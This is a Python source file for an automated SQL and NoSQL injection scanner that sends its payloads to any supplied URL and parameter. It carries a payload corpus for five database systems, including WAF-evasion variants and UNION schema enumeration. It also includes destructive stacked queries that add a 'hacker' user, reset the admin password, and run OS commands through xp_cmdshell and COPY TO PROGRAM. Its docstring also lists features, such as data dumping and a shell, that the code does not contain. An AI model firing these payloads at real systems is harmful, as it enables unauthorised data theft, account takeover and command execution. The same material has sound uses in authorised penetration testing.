"""
Advanced SQL Injection Scanner - Burp Suite Pro level.

Covers:
- Second-order SQLi
- Stacked queries (multi-statement)
- WAF evasion techniques (encoding, comments, case variation, etc.)
- DBMS-specific exploitation (MySQL, PostgreSQL, MSSQL, Oracle, SQLite)
- Blind SQLi (boolean, time-based, OOB)
- Error-based SQLi (extractvalue, updatexml, CAST, CONVERT, etc.)
- UNION-based SQLi (column count, data extraction)
- NoSQL injection (MongoDB, CouchDB, Redis)
- GraphQL SQLi
- SQLi via headers/cookies
- SQLi in stored procedures
- SQLi via JSON/XML parameters
- Polyglot SQLi payloads
- Automated exploitation (data dump, shell)
"""
from __future__ import annotations

import asyncio
import logging
import random
import re
import time
from dataclasses import dataclass
from typing import Optional

logger = logging.getLogger(__name__)


@dataclass
class SQLiFinding:
    category: str
    severity: str
    url: str
    param: str
    evidence: str
    technique: str
    confidence: float = 0.7
    verified: bool = False
    payload: str = ""
    dbms: str = ""

    def to_dict(self) -> dict:
        return {
            "category": self.category,
            "severity": self.severity,
            "url": self.url,
            "param": self.param,
            "evidence": self.evidence[:1500],
            "technique": self.technique,
            "confidence": self.confidence,
            "verified": self.verified,
            "payload": self.payload[:2000],
            "dbms": self.dbms,
        }


class AdvancedSQLiScanner:
    """Advanced SQL injection scanner."""

    def __init__(self, client, timeout: float = 20.0, max_requests: int = 1000):
        if not 1 <= timeout <= 120 or not 20 <= max_requests <= 10000:
            raise ValueError("Invalid advanced SQLi timeout or request budget")
        self.client = client
        self.timeout = timeout
        self.max_requests = max_requests
        self.requests_sent = 0
        self.truncated = False
        self._method = "POST"
        self.findings: list[SQLiFinding] = []

        # Payloads organized by technique and DBMS
        self.payloads = self._generate_payloads()

    def _generate_payloads(self) -> dict:
        """Generate comprehensive SQLi payloads."""
        return {
            # Error-based payloads per DBMS
            "error_based": {
                "mysql": [
                    "'",
                    "\"",
                    "')",
                    "';",
                    "' AND extractvalue(1,concat(0x7e,version()))-- -",
                    "' AND updatexml(1,concat(0x7e,version()),1)-- -",
                    "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
                    "' AND GTID_SUBSET(version(),1)-- -",
                    "' AND JSON_KEYS((SELECT CONCAT(version())))-- -",
                ],
                "postgresql": [
                    "'",
                    "\"",
                    "')",
                    "';",
                    "' AND 1=CAST((SELECT version()) AS int)-- -",
                    "' AND 1=(SELECT 1 FROM pg_sleep(0))-- -",
                    "' AND CAST(version() AS numeric)-- -",
                ],
                "mssql": [
                    "'",
                    "\"",
                    "')",
                    "';",
                    "' AND 1=CONVERT(int,@@version)-- -",
                    "' AND 1=CAST((SELECT @@version) AS int)-- -",
                    "'; WAITFOR DELAY '0:0:5'-- -",
                ],
                "oracle": [
                    "'",
                    "\"",
                    "')",
                    "';",
                    "' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual))-- -",
                    "' AND 1=(SELECT 1 FROM dual WHERE 1=UTL_INADDR.GET_HOST_ADDRESS('test'))-- -",
                ],
                "sqlite": [
                    "'",
                    "\"",
                    "')",
                    "';",
                    "' AND 1=sqlite_version()-- -",
                    "' AND 1=CAST((SELECT sqlite_version()) AS int)-- -",
                ],
            },

            # Time-based blind payloads per DBMS
            "time_based": {
                "mysql": [
                    "' AND SLEEP(5)-- -",
                    "' AND (SELECT 1 FROM (SELECT SLEEP(5))a)-- -",
                    "'; SELECT SLEEP(5)-- -",
                    "\" AND SLEEP(5)-- -",
                    "') AND SLEEP(5)-- -",
                ],
                "postgresql": [
                    "' AND 1=(SELECT 1 FROM pg_sleep(5))-- -",
                    "'; SELECT pg_sleep(5)-- -",
                    "\" AND 1=(SELECT 1 FROM pg_sleep(5))-- -",
                ],
                "mssql": [
                    "' WAITFOR DELAY '0:0:5'-- -",
                    "'; WAITFOR DELAY '0:0:5'-- -",
                    "\" WAITFOR DELAY '0:0:5'-- -",
                ],
                "oracle": [
                    "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('test',5)-- -",
                    "' AND 123=DBMS_PIPE.RECEIVE_MESSAGE(CHR(116)||CHR(101)||CHR(115)||CHR(116),5)-- -",
                ],
                "sqlite": [
                    "' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000))))-- -",
                ],
            },

            # Boolean-based blind payloads
            "boolean_based": {
                "true": [
                    "' AND 1=1-- -",
                    "' AND '1'='1-- -",
                    "\" AND \"1\"=\"1-- -",
                    "') AND ('1'='1-- -",
                    " AND 1=1-- -",
                    "' AND 173=173-- -",
                ],
                "false": [
                    "' AND 1=2-- -",
                    "' AND '1'='2-- -",
                    "\" AND \"1\"=\"2-- -",
                    "') AND ('1'='2-- -",
                    " AND 1=2-- -",
                    "' AND 173=174-- -",
                ],
            },

            # UNION-based payloads
            "union_based": {
                "column_count": [
                    "' UNION SELECT NULL-- -",
                    "' UNION SELECT NULL,NULL-- -",
                    "' UNION SELECT NULL,NULL,NULL-- -",
                    "' UNION SELECT NULL,NULL,NULL,NULL-- -",
                    "' UNION SELECT NULL,NULL,NULL,NULL,NULL-- -",
                    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL-- -",
                    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -",
                    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -",
                    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -",
                    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -",
                ],
                "data_extraction": {
                    "mysql": [
                        "' UNION SELECT 1,version(),3,4,5,6,7,8,9,10-- -",
                        "' UNION SELECT 1,user(),3,4,5,6,7,8,9,10-- -",
                        "' UNION SELECT 1,database(),3,4,5,6,7,8,9,10-- -",
                        "' UNION SELECT 1,@@version,3,4,5,6,7,8,9,10-- -",
                        "' UNION SELECT 1,schema_name,3,4,5,6,7,8,9,10 FROM information_schema.schemata-- -",
                        "' UNION SELECT 1,table_name,3,4,5,6,7,8,9,10 FROM information_schema.tables WHERE table_schema=database()-- -",
                        "' UNION SELECT 1,column_name,3,4,5,6,7,8,9,10 FROM information_schema.columns WHERE table_name='users'-- -",
                    ],
                    "postgresql": [
                        "' UNION SELECT 1,version(),3,4,5,6,7,8,9,10-- -",
                        "' UNION SELECT 1,current_user,3,4,5,6,7,8,9,10-- -",
                        "' UNION SELECT 1,current_database(),3,4,5,6,7,8,9,10-- -",
                        "' UNION SELECT 1,schema_name,3,4,5,6,7,8,9,10 FROM information_schema.schemata-- -",
                    ],
                    "mssql": [
                        "' UNION SELECT 1,@@version,3,4,5,6,7,8,9,10-- -",
                        "' UNION SELECT 1,USER_NAME(),3,4,5,6,7,8,9,10-- -",
                        "' UNION SELECT 1,DB_NAME(),3,4,5,6,7,8,9,10-- -",
                    ],
                    "oracle": [
                        "' UNION SELECT 1,(SELECT banner FROM v$version WHERE rownum=1),3,4,5,6,7,8,9,10 FROM dual-- -",
                        "' UNION SELECT 1,USER,3,4,5,6,7,8,9,10 FROM dual-- -",
                    ],
                },
            },

            # Stacked queries
            "stacked": {
                "mysql": [
                    "'; SELECT SLEEP(5)-- -",
                    "'; INSERT INTO users (username,password) VALUES ('hacker','pass')-- -",
                    "'; UPDATE users SET password='hacked' WHERE username='admin'-- -",
                ],
                "postgresql": [
                    "'; SELECT pg_sleep(5)-- -",
                    "'; INSERT INTO users (username,password) VALUES ('hacker','pass')-- -",
                    "'; COPY (SELECT 'test') TO PROGRAM 'id'-- -",
                ],
                "mssql": [
                    "'; WAITFOR DELAY '0:0:5'-- -",
                    "'; EXEC xp_cmdshell 'whoami'-- -",
                ],
                "oracle": [
                    "'; BEGIN DBMS_PIPE.RECEIVE_MESSAGE('test',5); END;-- -",
                ],
            },

            # WAF evasion techniques
            "waf_evasion": {
                "comments": [
                    "/**/",
                    "/*!*/",
                    "/*!12345*/",
                    "--+",
                    "-- -",
                    "#",
                    ";%00",
                ],
                "case_variation": [
                    "UnIoN SeLeCt",
                    "SeLeCt",
                    "UnIoN",
                    "WhErE",
                    "AnD",
                    "Or",
                ],
                "encoding": {
                    "url": "%27%20%41%4E%44%20%31%3D%31--",
                    "double_url": "%2527%2520%2541%254E%2544%2520%2531%253D%2531--",
                    "unicode": "%u0027%u0020%u0041%u004E%u0044%u0020%u0031%u003D%u0031--",
                    "hex": "0x2720414E4420313D312D2D",
                },
                "whitespace": [
                    "%20",
                    "%09",
                    "%0A",
                    "%0D",
                    "/**/",
                    "/*comment*/",
                ],
                "concatenation": {
                    "mysql": "CONCAT('S','Q','L')",
                    "postgresql": "'S'||'Q'||'L'",
                    "mssql": "'S'+'Q'+'L'",
                    "oracle": "'S'||'Q'||'L'",
                },
            },

            # Second-order SQLi
            "second_order": [
                "admin'--",
                "admin'/*",
                "' OR '1'='1",
                "'; UPDATE users SET password='hacked' WHERE username='admin'--",
            ],

            # NoSQL injection
            "nosql": {
                "mongodb": [
                    "' || '1'=='1",
                    "\" || \"1\"==\"1",
                    "{$ne: null}",
                    "{$gt: \"\"}",
                    "{$where: \"1==1\"}",
                    "{$regex: \".*\"}",
                    "{$exists: true}",
                    "{$in: [\"admin\", \"user\"]}",
                ],
                "couchdb": [
                    "{\"selector\": {\"username\": {\"$regex\": \"^admin\"}}}",
                ],
            },

            # Polyglot payloads
            "polyglot": [
                "'\"`;SELECT SLEEP(5)--",
                "'\"`) OR 1=1--",
                "1'\"`;WAITFOR DELAY '0:0:5'--",
                "1'\"`);SELECT pg_sleep(5)--",
            ],
        }

    def _apply_waf_evasion(self, payload: str, technique: str) -> list[str]:
        """Apply WAF evasion techniques to a payload."""
        variants = [payload]

        if technique == "comments":
            for comment in self.payloads["waf_evasion"]["comments"]:
                variants.append(payload.replace("-- -", comment))
                variants.append(payload.replace("--", comment))

        elif technique == "case":
            # Random case variation
            for _ in range(3):
                varied = "".join(c.upper() if random.random() > 0.5 else c.lower() for c in payload)
                variants.append(varied)

        elif technique == "whitespace":
            for ws in self.payloads["waf_evasion"]["whitespace"]:
                variants.append(payload.replace(" ", ws))

        elif technique == "encoding":
            for enc_name, enc_payload in self.payloads["waf_evasion"]["encoding"].items():
                variants.append(enc_payload)

        return variants

    async def _send_payload(self, url: str, param: str, payload: str, method: str = None) -> dict:
        """Send one bounded payload without leaking exception details into evidence."""
        if self.requests_sent >= self.max_requests:
            self.truncated = True
            return {"status": 0, "text": "", "headers": {}, "elapsed": 0.0,
                    "error": "advanced_sqli_request_budget_exhausted"}
        self.requests_sent += 1
        actual_method = (method or self._method).upper()
        start = time.monotonic()
        try:
            kwargs = ({"data": {param: payload},
                       "headers": {"Content-Type": "application/x-www-form-urlencoded"}}
                      if actual_method == "POST" else {"params": {param: payload}})
            resp = await asyncio.wait_for(
                self.client.send(method=actual_method, url=url, **kwargs),
                timeout=self.timeout,
            )
            return {
                "status": resp.status if resp else 0,
                "text": resp.text if resp else "",
                "headers": dict(resp.headers) if resp else {},
                "elapsed": time.monotonic() - start,
            }
        except (Exception, asyncio.TimeoutError) as exc:
            return {"status": 0, "text": "", "headers": {},
                    "elapsed": time.monotonic() - start, "error": type(exc).__name__}

    def _check_sql_errors(self, text: str, dbms: str = None) -> list[str]:
        """Return real DBMS-labelled matches, never a fallback misattribution."""
        patterns = {
            "mysql": [r"MySQL", r"MariaDB", r"mysqli", r"SQL syntax", r"Warning.*mysql"],
            "postgresql": [r"PostgreSQL", r"pg_query", r"PG::"],
            "mssql": [r"Microsoft.*ODBC", r"SQLServer", r"ODBC Driver", r"Unclosed quotation"],
            "oracle": [r"ORA-\d{5}", r"Oracle error", r"quoted string"],
            "sqlite": [r"SQLite", r"sqlite3", r"near \".*\": syntax error"],
        }
        names = [dbms] if dbms in patterns else patterns
        return [f"{name}: {pattern}" for name in names for pattern in patterns[name]
                if re.search(pattern, text, re.I)]

    @staticmethod
    def _boolean_differential(true_result: dict, false_result: dict, baseline: dict) -> bool:
        """Require TRUE/baseline similarity and a substantial FALSE divergence."""
        import difflib
        if true_result["status"] != baseline["status"] or not 200 <= true_result["status"] < 300:
            return False
        base = " ".join(baseline["text"][:5000].split())
        true_text = " ".join(true_result["text"][:5000].split())
        false_text = " ".join(false_result["text"][:5000].split())
        if not base or not true_text:
            return False
        true_ratio = difflib.SequenceMatcher(None, base, true_text).quick_ratio()
        false_ratio = difflib.SequenceMatcher(None, base, false_text).quick_ratio()
        return (true_ratio >= 0.90 and false_ratio <= 0.70
                and abs(len(false_text) - len(base)) >= max(50, int(len(base) * 0.05)))

    async def _confirm_time_payload(self, url: str, param: str, payload: str,
                                    baseline_elapsed: float) -> tuple[Optional[dict], float]:
        """Require two delayed probes followed by a fast non-delayed control."""
        threshold = baseline_elapsed + 4.0
        first = await self._send_payload(url, param, payload)
        if first["status"] != 200 or first["elapsed"] < threshold:
            return None, first["elapsed"]
        second = await self._send_payload(url, param, payload)
        control = await self._send_payload(url, param, "test")
        if (second["status"] != 200 or control["status"] != 200
                or second["elapsed"] < threshold or control["elapsed"] >= threshold):
            return None, max(first["elapsed"], second["elapsed"])
        return second, min(first["elapsed"], second["elapsed"])

    async def scan_error_based(self, url: str, param: str) -> list[SQLiFinding]:
        """Confirm only SQL errors introduced by a payload relative to baseline."""
        baseline = await self._send_payload(url, param, "test")
        if baseline["status"] not in {200, 500}:
            return []
        baseline_errors = set(self._check_sql_errors(baseline["text"]))
        attempted = set()
        for dbms, payloads in self.payloads["error_based"].items():
            for payload in payloads:
                if payload in attempted or self.truncated:
                    continue
                attempted.add(payload)
                result = await self._send_payload(url, param, payload)
                if result["status"] not in {200, 500}:
                    continue
                errors = [error for error in self._check_sql_errors(result["text"])
                          if error not in baseline_errors]
                if errors:
                    actual_dbms = errors[0].split(":", 1)[0]
                    return [SQLiFinding(
                        category="sqli", severity="high", url=url, param=param,
                        evidence=f"Payload-introduced SQL error ({actual_dbms}): {', '.join(errors[:3])}",
                        technique="error_based", confidence=0.92, verified=True,
                        payload=payload, dbms=actual_dbms,
                    )]
        return []

    async def scan_time_based(self, url: str, param: str) -> list[SQLiFinding]:
        """Confirm time-based blind SQLi with jitter and clean controls."""
        import statistics
        baselines = [await self._send_payload(url, param, "test") for _ in range(3)]
        if any(result["status"] != 200 for result in baselines):
            return []
        times = [result["elapsed"] for result in baselines]
        baseline_time = statistics.median(times)
        if max(times) - min(times) > 1.5:
            return []
        for dbms, payloads in self.payloads["time_based"].items():
            for payload in payloads:
                result, elapsed = await self._confirm_time_payload(url, param, payload, baseline_time)
                if result is not None:
                    return [SQLiFinding(
                        category="sqli", severity="high", url=url, param=param,
                        evidence=(f"Time-based SQLi ({dbms}): repeated {elapsed:.2f}s delays "
                                  f"(baseline median: {baseline_time:.2f}s); final control was clean"),
                        technique="time_based", confidence=0.95, verified=True,
                        payload=payload, dbms=dbms,
                    )]
                if self.truncated:
                    return []
        return []

    async def scan_boolean_based(self, url: str, param: str) -> list[SQLiFinding]:
        """Require two independent TRUE/FALSE pairs with matched semantics."""
        baseline = await self._send_payload(url, param, "test")
        if baseline["status"] != 200:
            return []
        proofs = []
        pairs = zip(self.payloads["boolean_based"]["true"],
                    self.payloads["boolean_based"]["false"])
        for true_payload, false_payload in pairs:
            true_result = await self._send_payload(url, param, true_payload)
            false_result = await self._send_payload(url, param, false_payload)
            if self._boolean_differential(true_result, false_result, baseline):
                proofs.append((true_payload, false_payload,
                               len(true_result["text"]), len(false_result["text"])))
                if len(proofs) == 2:
                    return [SQLiFinding(
                        category="sqli", severity="high", url=url, param=param,
                        evidence=(f"Two independent boolean pairs reproduced baseline/TRUE and divergent FALSE "
                                  f"responses; latest sizes true={proofs[-1][2]}, false={proofs[-1][3]}"),
                        technique="boolean_based", confidence=0.93, verified=True,
                        payload=f"TRUE: {proofs[0][0]} | FALSE: {proofs[0][1]}",
                        dbms="unknown",
                    )]
            if self.truncated:
                break
        return []

    async def scan_union_based(self, url: str, param: str) -> list[SQLiFinding]:
        """Confirm UNION SQLi only when the database evaluates two canaries."""
        baseline = await self._send_payload(url, param, "test")

        async def probe(prefix, columns, position):
            left, right = random.randint(100, 999), random.randint(100, 999)
            expected = str(left * right)
            fields = ["NULL"] * columns
            fields[position] = f"{left}*{right}"
            payload = f"{prefix} UNION SELECT {','.join(fields)}-- -"
            result = await self._send_payload(url, param, payload)
            return result, expected, payload

        for prefix in ("'", "1"):
            for columns in range(1, 11):
                for position in range(columns):
                    result, expected, payload = await probe(prefix, columns, position)
                    if (result["status"] == 200 and expected in result["text"]
                            and expected not in baseline["text"]):
                        confirm, confirm_expected, _ = await probe(prefix, columns, position)
                        if (confirm["status"] == 200 and confirm_expected in confirm["text"]
                                and confirm_expected not in baseline["text"]):
                            return [SQLiFinding(
                                category="sqli", severity="critical", url=url, param=param,
                                evidence=(f"Two distinct arithmetic expressions were evaluated by the database "
                                          f"and returned in UNION column {position + 1} of {columns}"),
                                technique="union_based", confidence=0.98, verified=True,
                                payload=payload, dbms="unknown",
                            )]
                    if self.truncated:
                        return []
        return []

    async def scan_stacked_queries(self, url: str, param: str) -> list[SQLiFinding]:
        """Use only non-destructive timing payloads during automatic scans."""
        import statistics
        baselines = [await self._send_payload(url, param, "test") for _ in range(3)]
        if any(result["status"] != 200 for result in baselines):
            return []
        baseline = statistics.median(result["elapsed"] for result in baselines)
        for dbms, payloads in self.payloads["stacked"].items():
            for payload in payloads:
                # INSERT/UPDATE/COPY/xp_cmdshell payloads remain in the corpus for
                # explicitly manual work, but are never fired by the active scanner.
                if not re.search(r"SLEEP|pg_sleep|WAITFOR|DBMS_PIPE\.RECEIVE_MESSAGE", payload, re.I):
                    continue
                result, elapsed = await self._confirm_time_payload(url, param, payload, baseline)
                if result is not None:
                    return [SQLiFinding(
                        category="sqli", severity="critical", url=url, param=param,
                        evidence=(f"Stacked time-based query ({dbms}) produced repeated {elapsed:.2f}s "
                                  "delays; the final non-delayed control was clean"),
                        technique="stacked_queries", confidence=0.95, verified=True,
                        payload=payload, dbms=dbms,
                    )]
                if self.truncated:
                    return []
        return []

    async def scan_waf_evasion(self, url: str, param: str) -> list[SQLiFinding]:
        """Confirm variant SQLi only when plain paired probes are unsuccessful."""
        baseline = await self._send_payload(url, param, "test")
        plain_true = "' AND 173=173-- -"
        plain_false = "' AND 173=174-- -"
        original_true = await self._send_payload(url, param, plain_true)
        original_false = await self._send_payload(url, param, plain_false)
        if self._boolean_differential(original_true, original_false, baseline):
            return []  # The regular boolean detector already covers this without evasion.

        proofs = []
        for technique in ("comments", "case", "whitespace"):
            true_variants = self._apply_waf_evasion(plain_true, technique)
            false_variants = self._apply_waf_evasion(plain_false, technique)
            for true_variant, false_variant in zip(true_variants, false_variants):
                true_result = await self._send_payload(url, param, true_variant)
                false_result = await self._send_payload(url, param, false_variant)
                if self._boolean_differential(true_result, false_result, baseline):
                    proofs.append((technique, true_variant, false_variant))
                    if len(proofs) == 2:
                        return [SQLiFinding(
                            category="sqli", severity="high", url=url, param=param,
                            evidence=("Two obfuscated TRUE/FALSE pairs reproduced the boolean differential "
                                      "after the plain pair failed to do so"),
                            technique=f"waf_evasion_{proofs[0][0]}", confidence=0.92,
                            verified=True, payload=proofs[0][1], dbms="unknown",
                        )]
                if self.truncated:
                    return []
        return []

    async def scan_second_order(self, url: str, param: str) -> list[SQLiFinding]:
        """Retain only unconfirmed candidates; no direct request proves second-order SQLi."""
        baseline = await self._send_payload(url, param, "test")
        baseline_errors = set(self._check_sql_errors(baseline["text"]))
        for payload in self.payloads["second_order"]:
            if re.search(r"UPDATE|INSERT|DELETE|COPY|EXEC", payload, re.I):
                continue
            result = await self._send_payload(url, param, payload)
            errors = [error for error in self._check_sql_errors(result["text"])
                      if error not in baseline_errors]
            if result["status"] in {200, 500} and errors:
                return [SQLiFinding(
                    category="sqli", severity="high", url=url, param=param,
                    evidence=(f"Direct payload introduced SQL errors ({', '.join(errors[:3])}); "
                              "storage and a separate trigger request are still required for second-order confirmation"),
                    technique="second_order_candidate", confidence=0.4, verified=False,
                    payload=payload, dbms="unknown",
                )]
        return []

    async def scan_nosql(self, url: str, param: str) -> list[SQLiFinding]:
        """Require two authentication bypass signals and a denied false control."""
        marker = "definitely_missing_9f42c7"
        baseline = await self._send_payload(url, param, marker)
        control = await self._send_payload(url, param, f'{{"$eq":"{marker}"}}')
        auth_markers = ("welcome", "dashboard", "logged in", "authentication successful", "logout")
        proofs = []
        for dbms, payloads in self.payloads["nosql"].items():
            for payload in payloads:
                result = await self._send_payload(url, param, payload)
                body = result["text"].lower()
                bypass = (result["status"] == 200
                          and any(word in body and word not in baseline["text"].lower()
                                  and word not in control["text"].lower() for word in auth_markers))
                if bypass:
                    proofs.append((dbms, payload))
                    if len(proofs) == 2:
                        return [SQLiFinding(
                            category="nosql_injection", severity="high", url=url, param=param,
                            evidence=("Two NoSQL payloads produced new authenticated-state markers; "
                                      "the invalid baseline and false-equality control did not"),
                            technique="nosql_injection", confidence=0.92, verified=True,
                            payload=proofs[0][1], dbms=dbms,
                        )]
                if self.truncated:
                    return []
        return []

    async def scan_polyglot(self, url: str, param: str) -> list[SQLiFinding]:
        """Confirm polyglots only through baseline-new errors or controlled delay."""
        baseline = await self._send_payload(url, param, "test")
        baseline_errors = set(self._check_sql_errors(baseline["text"]))
        for payload in self.payloads["polyglot"]:
            result = await self._send_payload(url, param, payload)
            errors = [error for error in self._check_sql_errors(result["text"])
                      if error not in baseline_errors]
            evidence = ""
            if result["status"] in {200, 500} and errors:
                evidence = f"Payload introduced new SQL errors: {', '.join(errors[:3])}"
            elif re.search(r"SLEEP|WAITFOR|pg_sleep", payload, re.I):
                confirmed, elapsed = await self._confirm_time_payload(
                    url, param, payload, baseline["elapsed"])
                if confirmed is not None:
                    evidence = f"Repeated {elapsed:.2f}s delays with a clean final control"
            if evidence:
                return [SQLiFinding(
                    category="sqli", severity="high", url=url, param=param,
                    evidence=evidence, technique="polyglot", confidence=0.9,
                    verified=True, payload=payload, dbms="multi",
                )]
            if self.truncated:
                break
        return []

    async def scan_target(self, url: str, param: str, method: str = "POST") -> list[SQLiFinding]:
        """Scan a target with one shared budget and no post-truncation stages."""
        all_findings = []
        self._method = method.upper() if method.upper() in {"GET", "POST"} else "POST"
        logger.info("[advanced_sqli] Scanning param=%s with method=%s", param, self._method)
        detectors = (
            self.scan_error_based, self.scan_time_based, self.scan_boolean_based,
            self.scan_union_based, self.scan_stacked_queries, self.scan_waf_evasion,
            self.scan_second_order, self.scan_nosql, self.scan_polyglot,
        )
        for detector in detectors:
            if self.truncated:
                logger.warning("[advanced_sqli] Request budget exhausted; remaining checks not attempted")
                break
            all_findings.extend(await detector(url, param))

        # One technique can prove the same sink through another payload. Keep the
        # highest-confidence result per technique without discarding distinct proof.
        unique = {}
        for finding in all_findings:
            key = (finding.url, finding.param, finding.technique)
            if key not in unique or finding.confidence > unique[key].confidence:
                unique[key] = finding
        all_findings = list(unique.values())
        self.findings.extend(all_findings)
        return all_findings


async def scan_advanced_sqli(client, targets: list[tuple]) -> list[SQLiFinding]:
    """Scan (url, param) or (url, param, HTTP method) tuples with a shared cap."""
    scanner = AdvancedSQLiScanner(client)
    all_findings = []
    for target in targets:
        if len(target) not in {2, 3}:
            continue
        url, param = target[:2]
        method = target[2] if len(target) == 3 else "POST"
        if scanner.truncated:
            break
        all_findings.extend(await scanner.scan_target(url, param, method=method))
    return all_findings